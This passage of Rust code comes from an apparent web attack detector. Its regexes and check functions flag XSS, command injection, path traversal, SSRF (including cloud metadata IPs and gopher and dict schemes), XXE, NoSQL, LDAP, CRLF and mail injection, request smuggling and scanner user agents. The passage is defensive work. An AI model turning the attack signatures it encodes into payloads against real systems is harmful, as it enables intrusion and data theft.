                r"(?i)(?:__proto__|_\$\$ND_FUNC\$\$_|constructor\s*(?:\.|\[['\x22])prototype\b|constructor\.constructor\s*\(|process\.mainModule|require\s*\(\s*['\x22]child_process['\x22]\s*\)|\bglobal\.process\b|\b__js_function\b|\x22resolved_model\x22[^}]{0,200}\x22_prefix\x22|!!python/object(?:/apply|/new)?|tag:yaml\.org,2002:python/|__import__\s*\(\s*['\x22]os['\x22]\s*\)|subprocess\.(?:Popen|call|check_output|run)\s*\(|\bos\.(?:system|popen)\s*\()",
            ),
            xxe_re: re_ascii(
                r"(?i)(?:<!entity\b[^>]{0,512}(?:system|public)\s+['\x22]|<!entity\s+%?\s*[a-z_][\w.-]*\s+['\x22]|<!doctype\b[^>]{0,512}(?:\[\s*<!(?:entity|element|attlist|notation)\b|\b(?:system|public)\s+['\x22])|<!doctype\s+[a-z_][\w.-]*\s*\[|<!element\s+[a-z_][\w.-]*\s+(?:any|\()|<!attlist\s+[a-z_][\w.-]*\s+|<!notation\s+[a-z_][\w.-]*\s+|<\s*xi:include\b[^>]{0,160}\bhref\s*=|\bxmlns:xi\s*=\s*['\x22]http://www\.w3\.org/2001/xinclude['\x22]|\bxmlns:xsl\s*=\s*['\x22]http://www\.w3\.org/1999/xsl/transform['\x22]|\bxsi:(?:noNamespace)?schemaLocation\s*=\s*['\x22]https?://|<\s*xsl:(?:stylesheet|transform|value-of|import|include|script)\b|\b(?:unparsed-text|fn:doc)\s*\(|\bsystem\s+['\x22](?:file|php|expect|gopher)://|document\s*\(\s*['\x22]file:)",
            ),
            nosql_re: re_ascii(
                r"(?i)(?:(?:[\x22'\{\s,])\$(?:ne|gt|gte|lt|lte|regex|where|nin|exists|elemMatch|lookup|accumulator|jsonSchema|expr|function|nor)[\x22']?\s*:|(?:[\x22'\{\s,])\$(?:in|eq|or|and|not)[\x22']?\s*:\s*(?:\[|\{|['\x22]|\d|null|true|false)|\[\$(?:ne|gt|gte|lt|lte|regex|where|nin|in|eq|exists|not|or|and)\]|(?:\$where\s*[:=]\s*['\x22]?\s*(?:function|this\.|sleep|\d+\s*[!=]=\s*\d+|['\x22]\w['\x22]\s*[!=]=))|['\x22]\s*(?:\|\||&&)\s*(?:['\x22]?\d{1,6}['\x22]?\s*[!=]=\s*['\x22]?\d{1,6}['\x22]?|['\x22][a-z0-9]{0,4}['\x22]\s*[!=]=\s*['\x22][a-z0-9]{0,4}['\x22]|true\b|!0\b|this\.[a-z_]\w*)|(?:['\x22]|\b\d)\s*;\s*(?:return\s*(?:\(\s*)?(?:true|1|['\x22]['\x22]\s*==)|var\s+\w+\s*=|while\s*\(\s*(?:1|true)\s*\)|sleep\s*\(\s*\d+\s*\))|\b(?:this\.(?:password|passwd|username|admin|secret|token)\b|this\.[a-z_]\w*\.match\s*\(|db\.[a-z_]\w*\.(?:find|insert|remove|drop|eval)\s*\(|new\s+date\s*\(\s*\)\s*;[^;]{0,60}while\s*\())",
            ),
            ldap_re: re_ascii(
                r"(?i)(?:\)\s*\(\s*(?:\||&|!|\*|(?:uid|cn|sn|mail|objectclass|userpassword|memberof|sAMAccountName|givenName|description)\s*=)|\)\s*\(\s*\(\s*(?:\||&|!)|\*\s*\)\s*\(\s*(?:\||&|!)|\)\s*\(\s*(?:&|\|)\s*\)|\*\s*\(\s*(?:\||&)\s*\([a-z0-9_.-]{1,32}\s*=|\(\s*(?:\||&|!)\s*\(\s*(?:uid|cn|sn|mail|objectclass|userpassword|password|member|sAMAccountName)\s*=|\(\s*(?:\||&|!)\s*\(\s*[a-z0-9_.-]{1,32}\s*=\s*\*|\(\s*(?:uid|cn|objectclass)\s*=\s*\*?\s*<nul>|\*\s*\)\s*(?:<nul>|%00)|\*\s*\)\s*\(\s*[a-z0-9_]+\s*=\*|\]\s*\|\s*//[a-z*]|count\s*\(\s*//\*|'\s*\]\s*or\s*'\s*1\s*'\s*=\s*'1|\b(?:string-length|substring)\s*\(\s*//|'\s*or\s+count\s*\(\s*/|//\*\[contains\s*\()",
            ),
            url_in_val: Regex::new(
                r"(?i)\b(https?|gopher|dict|ftp|ldap|tftp)://([^/\s\x22'&<>@]+@)?(\[[0-9a-fA-F:.]+\]|[^/\s:\x22'&<>?#]+)",
            )
            .unwrap(),
            ssrf_meta_host: re_ascii(
                r"(?i)\b(?:169\.254\.169\.254|169\.254\.170\.2|metadata\.google\.internal|100\.100\.100\.200|fd00:ec2::254)\b",
            ),
            analytics_url_keys: re_ascii(
                r"(?i)(?:accessurl|referrer|referer|page_url|pageurl|dl|dr|originurl|fromurl|sourceurl|landing_page)\s*=\s*$",
            ),
            crlf_split: re_ascii(
                r"(?i)(?:(?:<crlf>|%0d%0a|%0a|%0d|%c4%8a|%c4%8d|%c0%8a|%c0%8d|%e5%98%8a|%e5%98%8d)\s*(?:set-cookie:|location:|content-type:|content-length:|content-disposition:|content-security-policy:|transfer-encoding:|http/[12]\.[01]|host:|expires:|pragma:|server:|x-[a-z0-9_-]{2,32}:|cache-control:|access-control-allow-origin:|strict-transport-security:|refresh:|<script|<html|<svg|<img|<body|bcc:|cc:|to:|from:|subject:|mime-version:)|%e2%80%a8|%c2%85|%e5%98%8[ad]|%c0%8[ad])",
            ),
            mail_inj: re_ascii(
                r"(?i)(?:(?:<crlf>|%0d%0a|%0a|%0d|\\r\\n|\\r|\\n|\\u000[ad]|\\x0[ad]|\r\n|\r|\n)\s*(?:(?:bcc|cc|mime-version|reply-to|return-path|content-transfer-encoding|x-mailer)\s*(?::|%3a)|(?:to|from)\s*(?::|%3a)\s*[^\r\n]{0,64}@[a-z0-9.-]+|(?:helo|ehlo|vrfy|expn)\s+[a-z0-9._@-]+)|(?:<crlf>|%0d%0a|%0a|%0d|\\r\\n|\\n|\\u000[ad]|\\x0[ad])\s*subject\s*(?::|%3a)|(?:^|[=&\x22'\s,;])(?:bcc|cc|reply-to|return-path|mime-version|content-transfer-encoding)\s*(?::|%3a)\s*[^\s&\x22'<>]{1,64}@[a-z0-9.-]+|\b(?:mail\s+from|rcpt\s+to)\s*:\s*(?:<|[^\s\r\n]{1,64}@[a-z0-9.-]+)|-OQueueDirectory=|\bsendmail\s+-t\b|\$\{run\{|content-type\s*:\s*multipart/mixed\s*;)",
            ),
            open_redirect: re_ascii(
                r"(?i)(?:^|[?&])(?:redirect(?:_uri|_url|_to)?|next|return(?:_url|_to|url)?|dest(?:ination)?|redir|goto|continue|target|forward|out|url|callback)\s*=\s*(?:///+[a-z0-9.-]+\.[a-z]{2,}|/\\[a-z0-9.-]+|\\/[a-z0-9.-]+|https?://[^/\s&@]{1,64}@[a-z0-9.-]+\.[a-z]{2,})",
            ),
            scanner_ua: re_ascii(
                r"(?i)(?:^(?:UserA|user-a)gent$|Moz(?:illa/(?:6\.0|5\.(?:g|0 \(compatible; (?:Panoptic|AppScan;))|4\.0 \(Hydra\))|lila)|\b(?:sqlmap|nikto|nmap|masscan|zgrab|dirbuster|gobuster|wpscan|nuclei|acunetix|appspider|burpsuite|burp\s+collaborator|hydra|commix|havij|nessus|openvas|metasploit|xsstrike|ffuf|fuzz\s+faster|feroxbuster|dalfox|jaeles|w3af|arachni|appscan|netsparker|nettacker|netlab360|skipfish|webinspect|morfeus|zmeu|paros|pangolin|jsql|sqlninja|bbqsql|absinthe|bsqlbf|fimap|lfi\s*suite|lfimap|tplmap|sstimap|nosqlmap|ssrfmap|gopherus|dotdotpwn|wfuzz|patator|medusa|brutus|whatweb|whatwaf|wprecon|wpprobe|joomscan|droopescan|cmsmap|ratproxy|vega/|grabber|blackwidow|n-stealth|n-stalker|noseyparker|qualys|qualysguard|grendel-scan|dirb/|zaproxy|owasp\s+zap|wapiti|webscarab|invicti|ironwasp|libwhisker|xsser|sqlpowerinjector|dirsearch|rustscan|tenable|rapid7|nexpose|insightvm|interactsh|oastify|shodan|censys|webshag|cgichk|sqlsus|jbrofuzz|subfinder|httprint|httrack|webcopier|webstripper|emailcollector|emailextractor|fhscan|drupwn|foospidy|inspath|nsauditor|pmafind|toata|webbandit|libwww-perl|lwp-trivial|webzip|teleport\s+pro|larbin|betabot|bewica-security-scan|bfac|detectify|graphw00f|graphql-cop|hexometer|jorgee|l9explore|l9tcpid|kadimus|php2shell|securityagent|sitelockspider|sysscan|shortscan|tsunamisecurityscanner|trufflehog|tinja|ghauri|yeswehack-hunter)\b)",
            ),
            graphql_introspect: re_ascii(
                r"(?i)(?:\b__schema\b|\b__type\s*\(|(?:\{\s*\x22query\x22\s*:[^\}]{1,200}\}\s*,\s*){2,}\{\s*\x22query\x22\s*:|(?:@(?:skip|include|defer)\b[^@]{0,24}){4,})",
            ),
            graphql_alias: Regex::new(r"\b[a-zA-Z_]\w*\s*:\s*[a-zA-Z_]\w*\s*\(").unwrap(),
            smuggling_re: re_ascii(
                r"(?i)(?:content-length\s*:.*?(?:transfer-encoding|x-original-transfer-encoding)\s*:|(?:transfer-encoding|x-original-transfer-encoding)\s*:.*?content-length\s*:)",
            ),
            path_extract: Regex::new(r"\bpath=([^\s|]+)").unwrap(),
            sqli_subquery_taut: re_ascii(
                r"(?i)(?:['\x22`\)]\s*(?:or|and|xor|\|\||&&)\s*(?:\(\s*|not\s+)*(?:\d+\s*(?:=|!=|<>|<|>)\s*(?:\d+|\(\s*select\b)|['\x22`]\w*['\x22`]\s*(?:=|!=|<>|\blike\b)\s*['\x22`]?\w*['\x22`]?|['\x22`]\s*=\s*['\x22`]|true\b)|['\x22`]\s*;\s*(?:select|drop|exec|waitfor|declare|insert|update|delete)\b|(?:['\x22`]\s*#(?:\s|$|&)|(?:or|and)\s+\d+\s*=\s*\d+\s*#)|\b\d{1,6}\s+(?:or|and)\s+\d{1,6}\s*=\s*\d{1,6}(?:\s*(?:&|$|--|#|/\*|;)))",
            ),
            sqli_extra_func: re_ascii(
                r"(?i)(?:\b(?:dbms_lock\.sleep|dbms_pipe\.receive_message|utl_http\.request|utl_inaddr\.get_host_address)\s*\(|\b(?:from|join)\s+(?:mysql\.user|pg_catalog\.pg_tables|sqlite_master)\b|\b(?:xp_dirtree|master\.\.xp_\w+)\b|\b(?:database|user|current_user|system_user|schema)\s*\(\s*\)\s*(?:,|\)|--|\#|/\*|;|'|\x22)|@@(?:hostname|basedir|global\.version)\b|\bchr\s*\(\s*\d{2,3}\s*,|\bcase\s+when\s+(?:\d+\s*=\s*\d+|\([^)]{1,40}\))\s+then\b|\bif\s*\(\s*\d+\s*=\s*\d+\s*,\s*(?:sleep|benchmark|pg_sleep)\s*\()",
            ),
            sqli_extra_stacked: re_ascii(
                r"(?i)(?:\bdeclare\s+@[a-z_]\w*\s+(?:n?var)?char\s*\(|\bexec(?:ute)?\s*\(\s*['\x22][^'\x22]{0,80}(?:xp_|sp_|master\.\.|select\s|cmdshell))",
            ),
            sqli_referer_search: Regex::new(
                r"(?i)(?:Referer:/search\?[^;]{0,2000}|\x22?(?:referer|referrer|loc|url|dl|dr|u|r)\x22?\s*[:=]\s*\x22?https?://[^\x22&\s]{1,120}/search/?\?(?:q|searchQuery)=[^\x22&\n]{1,2000}|(?:^|[?&\s])(?:q|searchQuery)=site:[a-z0-9.-]+\s+[^&\n]{1,2000}|path=/search/?\s+query=(?:q|searchQuery)=[^&\n]{1,2000})",
            )
            .unwrap(),
        }
    }

    fn check_js_uri(&self, s: &str) -> bool {
        // Per WHATWG URL spec, browsers strip ASCII tab/CR/LF inside scheme names (`java\tscript:`)
        let low = if s.contains('\t') || s.contains('\r') || s.contains('\n') {
            s.replace(['\t', '\r', '\n'], "").to_ascii_lowercase()
        } else {
            s.to_ascii_lowercase()
        };
        for needle in ["javascript:", "vbscript:"] {
            let mut off = 0usize;
            while let Some(pos) = low[off..].find(needle) {
                let abs = off + pos + needle.len();
                let mut rest = low[abs..].trim_start();
                // Skip leading JS single-line or block comments
                if rest.starts_with("//") {
                    if let Some(nl) = rest.find('\n') {
                        rest = rest[nl + 1..].trim_start();
                    }
                } else if rest.starts_with("/*") {
                    if let Some(end) = rest.find("*/") {
                        rest = rest[end + 2..].trim_start();
                    }
                }
                // Exclude benign no-op `javascript:void(0)` / `javascript:void()`
                let is_noop_void = if let Some(after_v) = rest.strip_prefix("void") {
                    let av = after_v.trim_start();
                    if let Some(inside) = av.strip_prefix('(') {
                        let ins = inside.trim_start();
                        ins.starts_with(')') || ins.starts_with("0)") || ins.starts_with("0 )")
                    } else {
                        false
                    }
                } else {
                    false
                };
                if !is_noop_void && !rest.is_empty() {
                    let starts_exec = rest.starts_with("window.")
                        || rest.starts_with("document.")
                        || rest.starts_with("location.")
                        || rest.starts_with("top.")
                        || rest.starts_with("parent.")
                        || rest.starts_with("self.")
                        || rest.starts_with("this.")
                        || rest.starts_with("new ")
                        || rest.starts_with("throw ")
                        || rest.starts_with("import(")
                        || rest.starts_with('`')
                        || rest.starts_with('\'')
                        || rest.starts_with('"')
                        || rest.starts_with("void(")
                        || {
                            // identifier followed by `(`
                            let b0 = rest.as_bytes()[0];
                            if b0.is_ascii_alphabetic() || b0 == b'_' || b0 == b'$' {
                                let id_end = rest
                                    .bytes()
                                    .take_while(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'$' | b'.'))
                                    .count();
                                let tail = rest[id_end..].trim_start();
                                tail.starts_with('(') || tail.starts_with('`')
                            } else {
                                false
                            }
                        };
                    if starts_exec {
                        return true;
                    }
                }
                off = abs;
            }
        }
        false
    }

    pub fn check_xss(&self, text: &str) -> Option<&'static str> {
        let needs_deobf = text.contains('\\')
            || text.contains("&#")
            || text.contains("&lt;")
            || text.contains("&gt;")
            || text.contains("&LT;")
            || text.contains("&bsol;")
            || text.contains("&BSOL;")
            || text.contains("%u")
            || text.contains("%U")
            || (text.len() <= 16_384 && text.contains('+') && (text.contains('\'') || text.contains('"')));
        let owned;
        let s: &str = if needs_deobf {
            owned = deobfuscate_js(text);
            &owned
        } else {
            text
        };
        let sb = s.as_bytes();
        let has_lt = s.contains('<');
        if has_lt {
            if self.xss_script_tag.is_match(sb) {
                return Some("xss:script_tag");
            }
            if s.contains('=') && self.xss_tag_event.is_match(sb) {
                return Some("xss:event_handler");
            }
            if self.xss_active_frame_src.is_match(sb)
                || self.xss_active_tag_sink.is_match(sb)
                || self.xss_style_sink.is_match(sb)
                || self.xss_obj_param.is_match(sb)
            {
                return Some("xss:active_tag_sink");
            }
            if s.contains("<!--") && self.xss_ssi.is_match(sb) {
                return Some("xss:ssi_directive");
            }
        }
        if s.contains('=') && self.xss_event_handler.is_match(sb) {
            return Some("xss:event_handler");
        }
        if s.contains(':') && self.check_js_uri(s) {
            return Some("xss:js_uri_exec");
        }
        if s.contains(':') && self.xss_data_html.is_match(sb) {
            return Some("xss:data_uri_html");
        }
        if s.contains('=') && self.xss_style_sink.is_match(sb) {
            return Some("xss:active_tag_sink");
        }
        if (s.contains('(') || s.contains('`') || s.contains('[') || s.contains('.') || s.contains('{') || s.contains("+ADw-") || has_lt)
            && self.xss_exec_call.is_match(sb)
        {
            return Some("xss:js_exec_sink");
        }
        if s.contains("[]") && self.xss_jsfuck.is_match(sb) {
            return Some("xss:jsfuck_obfuscation");
        }
        None
    }

    fn extract_non_ref_headers(text: &str) -> Option<String> {
        let (_, hdr) = text.split_once(" hdr=")?;
        let mut out = String::new();
        for seg in hdr.split(" ; ") {
            let s = seg.trim();
            if let Some((hk, hv)) = s.split_once(':') {
                let hkl = hk.trim().to_ascii_lowercase();
                if !matches!(
                    hkl.as_str(),
                    "referer" | "origin" | "host" | "content-type" | "authorization" | "proxy-authorization"
                ) {
                    if !out.is_empty() {
                        out.push(' ');
                    }
                    out.push_str(hv.trim());
                }
            }
        }
        if out.is_empty() {
            None
        } else {
            Some(out)
        }
    }

    pub fn check_cmdi(&self, text: &str) -> Option<&'static str> {
        if self.cmdi_shellshock.is_match(text.as_bytes()) {
            return Some("cmdi:shellshock");
        }
        let no_hdr = text.split(" hdr=").next().unwrap_or(text);
        let extra_hdr = Self::extract_non_ref_headers(text);
        let owned_zone;
        let payload_zone: &str = match extra_hdr {
            Some(ref eh) => {
                owned_zone = format!("{} {}", no_hdr, eh);
                &owned_zone
            }
            None => no_hdr,
        };
        let needs_ifs = payload_zone.contains("$IFS")
            || payload_zone.contains("${IFS}")
            || payload_zone.contains("${ifs}");
        let needs_q = payload_zone.contains("''")
            || payload_zone.contains("\"\"")
            || payload_zone.contains("$@")
            || payload_zone.contains("$*");
        let norm_owned;
        let norm: &str = if needs_ifs || needs_q {
            let mut s = payload_zone
                .replace("${IFS}", " ")
                .replace("${ifs}", " ")
                .replace("$IFS", " ");
            if needs_q {
                for _ in 0..3 {
                    let next = s
                        .replace("''", "")
                        .replace("\"\"", "")
                        .replace("$@", "")
                        .replace("$*", "");
                    if next == s {
                        break;
                    }
                    s = next;
                }
            }
            norm_owned = s;
            &norm_owned
        } else {
            payload_zone
        };
        let nb = norm.as_bytes();
        if self.cmdi_chain.is_match(nb) || self.cmdi_wildcard_bin.is_match(nb) {
            return Some("cmdi:shell_chain");
        }
        if self.cmdi_os_targets.is_match(text.as_bytes())
            || (norm.len() != text.len() && self.cmdi_os_targets.is_match(nb))
        {
            return Some("cmdi:os_sink_or_php");
        }
        None
    }

    pub fn check_lfi_rfi(&self, text: &str) -> Option<&'static str> {
        let url_zone = text
            .split(" body=")
            .next()
            .unwrap_or(text)
            .split(" hdr=")
            .next()
            .unwrap_or(text);
        if self.lfi_sensitive.is_match(text.as_bytes()) {
            return Some("lfi:sensitive_file_or_wrapper");
        }
        if self.lfi_bad_utf8.is_match(url_zone.as_bytes()) {
            return Some("lfi:overlong_utf8_traversal");
        }
        if self.rfi_remote_ip.is_match(url_zone.as_bytes()) {
            return Some("rfi:remote_ip_include");
        }
        if let Some(caps) = self.path_extract.captures(text) {
            let p = &caps[1];
            let pl = p.to_ascii_lowercase();
            if p.contains("..;") {
                return Some("lfi:path_param_traversal");
            }
            if p.contains("../")
                || p.contains("..\\")
                || p.ends_with("/..")
                || p.contains("..<bad_utf8>")
                || pl.contains("%2e%2e")
                || pl.contains("%25252e")
                || pl.contains("%c0%ae")
                || pl.contains("%c0%af")
                || pl.contains("%c0%2f")
                || pl.contains("%c0%5c")
                || pl.contains("%c1%9c")
                || pl.contains("%e0%80%af")
                || pl.contains("%u002e%u002e")
                || pl.contains("%uff0e")
                || pl.contains("%u2215")
                || pl.contains("%u2216")
                || pl.contains("..%ef%bc%8f")
            {
                return Some("lfi:path_traversal");
            }
            if p.contains("..") {
                let mut depth = 0i32;
                let mut stack: Vec<&str> = Vec::new();
                for seg in p.split(['/', '\\']) {
                    if seg.is_empty() || seg == "." {
                        continue;
                    }
                    if seg == ".." || seg.starts_with("..;") {
                        depth -= 1;
                        if depth < 0 {
                            return Some("lfi:root_escape_traversal");
                        }
                        stack.pop();
                    } else {
                        depth += 1;
                        stack.push(seg);
                    }
                }
                let norm = format!("/{}", stack.join("/"));
                if self.lfi_sensitive.is_match(norm.as_bytes()) {
                    return Some("lfi:normalized_sensitive_target");
                }
            }
        }
        let no_hdr = text.split(" hdr=").next().unwrap_or(text);
        let non_path = self.path_extract.replace(no_hdr, "");
        if self.lfi_param_trav.is_match(non_path.as_bytes()) {
            return Some("lfi:param_traversal");
        }
        if let Some(ref extra_hdr) = Self::extract_non_ref_headers(text) {
            if self.lfi_param_trav.is_match(extra_hdr.as_bytes()) {
                return Some("lfi:header_traversal");
            }
        }
        if let Some((_, hdr_part)) = text.split_once("hdr=") {
            if self.lfi_header_trav.is_match(hdr_part.as_bytes()) {
                return Some("lfi:header_traversal");
            }
        }
        None
    }

    pub fn check_ssrf(&self, text: &str) -> Option<&'static str> {
        let no_hdr = text.split(" hdr=").next().unwrap_or(text);
        let extra_hdr = Self::extract_non_ref_headers(text);
        let payload_zone_owned;
        let payload_zone: &str = match extra_hdr {
            Some(ref eh) => {
                payload_zone_owned = format!("{} {}", no_hdr, eh);
                &payload_zone_owned
            }
            None => no_hdr,
        };
        if self.ssrf_meta_host.is_match(payload_zone.as_bytes()) {
            return Some("ssrf:metadata_host");
        }
        for caps in self.url_in_val.captures_iter(payload_zone) {
            let scheme = caps[1].to_ascii_lowercase();
            let host = &caps[3];
            if matches!(scheme.as_str(), "gopher" | "dict" | "tftp" | "ldap") {
                return Some("ssrf:dangerous_scheme");
            }
            if host_is_internal_ssrf(host) {
                let m = caps.get(0).unwrap();
                let b_start = floor_char_boundary(payload_zone, m.start().saturating_sub(28));
                let before = &payload_zone[b_start..m.start()];
                let hlow = host.to_ascii_lowercase();
                if matches!(hlow.as_str(), "localhost" | "127.0.0.1")
                    && self.analytics_url_keys.is_match(before.as_bytes())
                {
                    continue;
                }
                return Some("ssrf:internal_or_obfuscated_ip");
            }
        }
        None
    }

    pub fn scan_non_sql_vectors(
        &self,
        text: &str,
        raw_text: &str,
        flags: &mut [f32; 8],
    ) -> Vec<String> {
        let mut hits: Vec<String> = Vec::new();
        let tb = text.as_bytes();
        if let Some(h) = self.check_xss(text) {
            flags[1] = 1.0;
            hits.push(h.to_string());
        }
        if let Some(h) = self.check_cmdi(text) {
            flags[2] = 1.0;
            hits.push(h.to_string());
        }
        if let Some(h) = self.check_lfi_rfi(text) {
            flags[3] = 1.0;
            hits.push(h.to_string());
        }
        if (text.contains('{') || text.contains('<') || text.contains("#set"))
            && self.ssti_jndi.is_match(tb)
        {
            flags[4] = 1.0;
            hits.push("ssti_jndi:template_or_lookup".to_string());
        }
        if (text.contains("<?")
            || text.contains('{')
            || text.contains("$_")
            || text.contains('(')
            || text.contains(':')
            || text.contains('#'))
            && self.php_attack.is_match(tb)
        {
            flags[2] = 1.0;
            hits.push("php:code_or_deser".to_string());
        }
        if (text.contains('.')
            || text.contains('#')
            || text.contains('@')
            || text.contains('$')
            || text.contains(':')
            || text.contains("rO0AB"))
            && self.java_attack.is_match(tb)
        {
            flags[4] = 1.0;
            hits.push("java:rce_or_deser".to_string());
        }
        if (text.contains('_')
            || text.contains("prototype")
            || text.contains("constructor")
            || text.contains("process")
            || text.contains("require")
            || text.contains("python")
            || text.contains("subprocess")
            || text.contains("os."))
            && self.node_rsc.is_match(tb)
        {
            flags[4] = 1.0;
            hits.push("node_rsc:proto_or_rce".to_string());
        }
        if (text.contains('<') || text.contains("file:") || text.contains("xmlns:") || text.contains("schemaLocation") || text.contains("unparsed-text") || text.contains("fn:doc") || text.contains("SYSTEM") || text.contains("system"))
            && self.xxe_re.is_match(tb)
        {
            flags[4] = 1.0;
            hits.push("xxe:external_entity".to_string());
        }
        if (text.contains('$')
            || text.contains("==")
            || text.contains("!=")
            || text.contains("||")
            || text.contains("&&")
            || text.contains(';')
            || text.contains("db.")
            || text.contains("this.")
            || text.contains("Date("))
            && self.nosql_re.is_match(tb)
        {
            flags[6] = 1.0;
            hits.push("nosql:operator_injection".to_string());
        }
        if (text.contains('(') || text.contains(')') || text.contains("//"))
            && self.ldap_re.is_match(tb)
        {
            flags[6] = 1.0;
            hits.push("ldap:filter_injection".to_string());
        }
        if let Some(h) = self.check_ssrf(text) {
            flags[5] = 1.0;
            hits.push(h.to_string());
        }
        let no_hdr = text.split(" hdr=").next().unwrap_or(text);
        let raw_body_mail = if !raw_text.is_empty() {
            raw_text
                .split_once("\r\n\r\n")
                .or_else(|| raw_text.split_once("\n\n"))
                .map(|x| truncate_utf8(x.1, 4096))
                .unwrap_or("")
        } else {
            ""
        };
        let extra_hdr_mail = Self::extract_non_ref_headers(text);
        let raw_head_crlf = if !raw_text.is_empty() {
            truncate_utf8(raw_text, 4096)
        } else {
            ""
        };
        let has_crlf_cue = text.contains("<crlf>")
            || text.contains('%')
            || raw_head_crlf.contains('%');
        let has_mail_cue = no_hdr.contains(':')
            || no_hdr.contains("%3a")
            || no_hdr.contains("%3A")
            || no_hdr.contains("QueueDirectory")
            || no_hdr.contains("sendmail")
            || no_hdr.contains("${run{")
            || raw_body_mail.contains(':')
            || raw_body_mail.contains("%3a")
            || raw_body_mail.contains("%3A")
            || raw_body_mail.contains("QueueDirectory")
            || raw_body_mail.contains("sendmail")
            || raw_body_mail.contains("${run{")
            || extra_hdr_mail
                .as_deref()
                .map(|eh| {
                    eh.contains(':')
                        || eh.contains("%3a")
                        || eh.contains("%3A")
                        || eh.contains("QueueDirectory")
                        || eh.contains("sendmail")
                        || eh.contains("${run{")
                })
                .unwrap_or(false);
        if (has_crlf_cue
            && (self.crlf_split.is_match(tb)
                || (!raw_head_crlf.is_empty() && self.crlf_split.is_match(raw_head_crlf.as_bytes()))))
            || (has_mail_cue
                && (self.mail_inj.is_match(no_hdr.as_bytes())
                    || (!raw_body_mail.is_empty() && self.mail_inj.is_match(raw_body_mail.as_bytes()))
                    || extra_hdr_mail
                        .as_deref()
                        .map(|eh| self.mail_inj.is_match(eh.as_bytes()))
                        .unwrap_or(false)))
        {
            flags[7] = 1.0;
            hits.push("crlf_mail:header_injection".to_string());
        }
        if self.open_redirect.is_match(no_hdr.as_bytes()) {
            flags[6] = 1.0;
            hits.push("protocol:open_redirect".to_string());
        }
        // OWASP CRS 913100: Automated security scanner / exploit-tool User-Agent detection (strictly User-Agent header ONLY!)
        let mut ua_scanner_hit = false;
        if let Some((_, hdr_blk)) = text.split_once(" hdr=") {
            for seg in hdr_blk.split(" ; ") {
                if let Some((hk, hv)) = seg.trim().split_once(':') {
                    if hk.trim().eq_ignore_ascii_case("user-agent") && self.scanner_ua.is_match(hv.trim().as_bytes()) {
                        ua_scanner_hit = true;
                        break;
                    }
                }
            }
        }
        if !ua_scanner_hit && !raw_text.is_empty() {
            let hdr_blk_raw = raw_text
                .split("\r\n\r\n")
                .next()
                .unwrap_or(raw_text)
                .split("\n\n")
                .next()
                .unwrap_or(raw_text);
            for ln in hdr_blk_raw.lines().skip(1) {
                if let Some((hk, hv)) = ln.split_once(':') {
                    if hk.trim().eq_ignore_ascii_case("user-agent") && self.scanner_ua.is_match(hv.trim().as_bytes()) {
                        ua_scanner_hit = true;
                        break;
                    }
                }
            }
        }
        if ua_scanner_hit {
            flags[6] = 1.0;
            hits.push("scanner:exploit_user_agent".to_string());
        }
        if self.graphql_introspect.is_match(tb)
            || (text.to_ascii_lowercase().contains("graphql")
                && self.graphql_alias.find_iter(text).count() >= 3)
        {
            flags[6] = 1.0;
            hits.push("graphql:introspection_or_batching".to_string());
        }
        let hdr_src = if !raw_text.is_empty() {
            raw_text
                .split("\r\n\r\n")
                .next()
                .unwrap_or(raw_text)
                .split("\n\n")
                .next()
                .unwrap_or(raw_text)
        } else {
            text
        };
        let hdr_flat = hdr_src.replace("\r\n", " ").replace('\n', " ");
        let dup_cl = hdr_src
            .lines()
            .skip(1)
            .filter(|ln| {
                ln.split_once(':')
                    .map(|(k, _)| k.trim().eq_ignore_ascii_case("content-length"))
                    .unwrap_or(false)
            })
            .count()
            > 1;
        if dup_cl || self.smuggling_re.is_match(hdr_flat.as_bytes()) {
            flags[6] = 1.0;
            hits.push("protocol:http_request_smuggling".to_string());
        }
        hits
    }

    pub fn strip_benign_search_referrers_for_sqli(&self, text: &str) -> String {
        let t_low = text.to_ascii_lowercase();
        if !t_low.contains("search?q=")
            && !t_low.contains("search/?")
            && !t_low.contains("searchquery=")
            && !t_low.contains("q=site:")
        {
            return text.to_string();
        }
        self.sqli_referer_search
            .replace_all(text, |caps: &regex::Captures| {
                let full_seg = caps.get(0).unwrap().as_str();
                let (seg, trailing) = if let Some(pos) = full_seg.find(" body=").or_else(|| full_seg.find(" hdr=")) {
                    (&full_seg[..pos], &full_seg[pos..])
                } else {
                    (full_seg, "")
                };
                let q_part = seg
                    .split_once("?q=")
                    .or_else(|| seg.split_once("searchQuery="))
                    .or_else(|| seg.split_once("query=q="))
                    .or_else(|| seg.split_once("q=site:"))
                    .map(|x| x.1)
                    .unwrap_or(seg);
                let q_low = q_part.to_ascii_lowercase();
                let has_sqli_danger = q_part.bytes().any(|b| matches!(b, b'\'' | b'"' | b'`' | b';' | b'#'))
                    || q_part.contains("/*")
                    || q_part.contains("--")
                    || q_low.contains("union select")
                    || q_low.contains("union all select")
                    || q_low.contains("sleep(")
                    || q_low.contains("pg_sleep(")
                    || q_low.contains("benchmark(")
                    || q_low.contains("waitfor ")
                    || q_low.contains("extractvalue(");
                if has_sqli_danger {
                    return full_seg.to_string();
                }
                let has_non_ascii = q_part.chars().any(|c| (c as u32) > 127)
                    || q_part.contains("%E")
                    || q_part.contains("%e");
                if has_non_ascii
                    || q_low.contains("site:")
                    || seg.to_ascii_lowercase().contains("q=site:")
                    || q_part.split_whitespace().count() >= 4
                {
                    format!("Referer:/search?q=<search_query>{}", trailing)
                } else {
                    full_seg.to_string()
                }
            })
            .into_owned()
    }

    pub fn check_sqli_full(&self, sql_guard: &SqlGuard, text: &str) -> Option<&'static str> {
        let cleaned = self.strip_benign_search_referrers_for_sqli(text);
        let mut unescaped = if cleaned.contains("\\\"") {
            cleaned.replace("\\\"", "\"")
        } else {
            cleaned
        };
        if unescaped.contains("%u") || unescaped.contains("%U") {
            unescaped = decode_iis_percent_u(&unescaped);
        }
        if unescaped.contains('+') && unescaped.contains("query=") {
            if let Some(q_pos) = unescaped.find("query=") {
                let q_start = q_pos + 6;
                let rest = &unescaped[q_start..];
                let q_end = rest
                    .find(" body=")
                    .or_else(|| rest.find(" hdr="))
                    .map(|o| q_start + o)
                    .unwrap_or(unescaped.len());
                let q_rep = unescaped[q_start..q_end].replace('+', " ");
                unescaped.replace_range(q_start..q_end, &q_rep);
            }
        }
        if unescaped.contains('+')
            && unescaped.contains("body=")
            && !unescaped.contains("body={")
            && !unescaped.contains("body=[")
        {
            if let Some(b_pos) = unescaped.find("body=") {
                let b_start = b_pos + 5;
                let rest = &unescaped[b_start..];
                let b_end = rest
                    .find(" hdr=")
                    .map(|o| b_start + o)
